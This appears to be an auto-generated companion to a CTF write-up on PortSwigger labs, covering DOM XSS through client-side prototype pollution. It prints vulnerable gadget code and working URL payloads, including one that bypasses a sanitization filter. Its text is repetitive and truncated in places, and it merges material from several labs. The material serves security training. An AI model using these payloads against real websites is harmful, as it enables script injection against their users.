# DOM XSS via client-side prototype pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D2B4D5CB5451B15`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Prototype-Pollution/Prototype-1/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Client-side prototype pollution via flawed sanitization! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Client-side prototype pollution via flawed sanitization! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Client-side prototype pollution via flawed sanitization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find a source that you can use to add arbitrary properties to the global `Object.prototype
- Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)
- Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)
- Identify a gadget property that allows you to execute arbitrary JavaScript

## Tools

burpsuite, file

## Phases

### exploitation: Find a source that you can use to add arbitrary properties to the global `Object.prototype`

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```js
vulnerable-website.com/?__proto__[foo]=bar
```

### exploitation: Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 2)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```js
Object.prototype.foo
// "bar" indicates that you have successfully polluted the prototype
// undefined indicates that the attack was not successful
```

### exploitation: Find a source that you can use to add arbitrary properties to the global `Object.prototype` (command 3)

To find a source (Inputs that are under attacker's control), we can do it manually: 1. Try to inject an arbitrary property via the query string, URL fragment, and any web message data. For example: 2. In the browser console, inspect the Object.prototype to see if we have successfully polluted it with our arbitrary property: 3. If the property was not added to the global prototype, try using different techniques, such as switching to dot notation rather than bracket notation, or vice versa: 4. Re

```js
vulnerable-website.com/?__proto__.foo=bar
```

### analysis: Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLogger.js JavaScript file, we can see there is config object: In here, we see the config object has a property called transport_url, which is to set element attribute's src value. That being said, that transport_url property is to dynamically append JavaScript file to the DOM. Hence, this is a sink (Unsafe function). Also, the transport_url property is NOT defined for the config object. Armed with above information, we can try to control the src attribute of the element via pollutin

```js
async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};

    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
```

**Expected:** we see the config object has a property called transport_url, which is to set element attribute's src value.

### analysis: Combine these to call `alert()`

Now, we can send a request that set the transport_url property to anything: Then, use the browser "Elements" tab to confirm we can controll the src attribute of the element: As you can see, we changed the element's src attribute to bar! Finally, we can craft a payload that exploit the DOM-based XSS via polluting the transport_url property in config object:

```js
/?__proto__[transport_url]=bar
```

### analysis: Combine these to call `alert()` (command 2)

Now, we can send a request that set the transport_url property to anything: Then, use the browser "Elements" tab to confirm we can controll the src attribute of the element: As you can see, we changed the element's src attribute to bar! Finally, we can craft a payload that exploit the DOM-based XSS via polluting the transport_url property in config object:

```js
/?__proto__[transport_url]=data:,alert(document.domain);//
```

### analysis: Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLoggerConfigurable.js, we see this: The object config's attribute transport_url is being parsed to an element's src attribute! This is the sink (Dangerous function). However, the method Object.defineProperty() has set the attribute transport_url to non-writable, which is not exploitable. Luckly, since we can add an arbitrary value to method Object.defineProperty(), we can still trigger an DOM-based XSS!

```js
Object.defineProperty(config, 'transport_url', {configurable: false, writable: false});
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
```

**Expected:** we see this: The object config's attribute transport_url is being parsed to an element's src attribute! This is the sink (Dangerous function).

### analysis: Combine these to call `alert()`

Now, we can use the value attribute in descriptor object in method Object.defineProperty() to write an arbitrary src value: Armed with above information, we can craft a payload that'll trigger an DOM-based XSS:

```js
/?__proto__[value]=data:,alert(document.domain);
```

### analysis: Identify a gadget property that allows you to execute arbitrary JavaScript

In the searchLoggerFiltered.js, we see this: This function searchLogger() has an object called config, and it's attribute transport_url is being parsed to an element's src attribute! Armed with above information, we can pollute the transport_url attribute the trigger an DOM-based XSS payload!

```js
async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};
    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }
    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}
```

### analysis: Combine these to call `alert()`

Payload:

```js
/?__pro__proto__to__[transport_url]=data:,alert(document.domain);
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Prototype-Pollution/Prototype-1/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-1/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-4/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Prototype-Pollution/Prototype-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
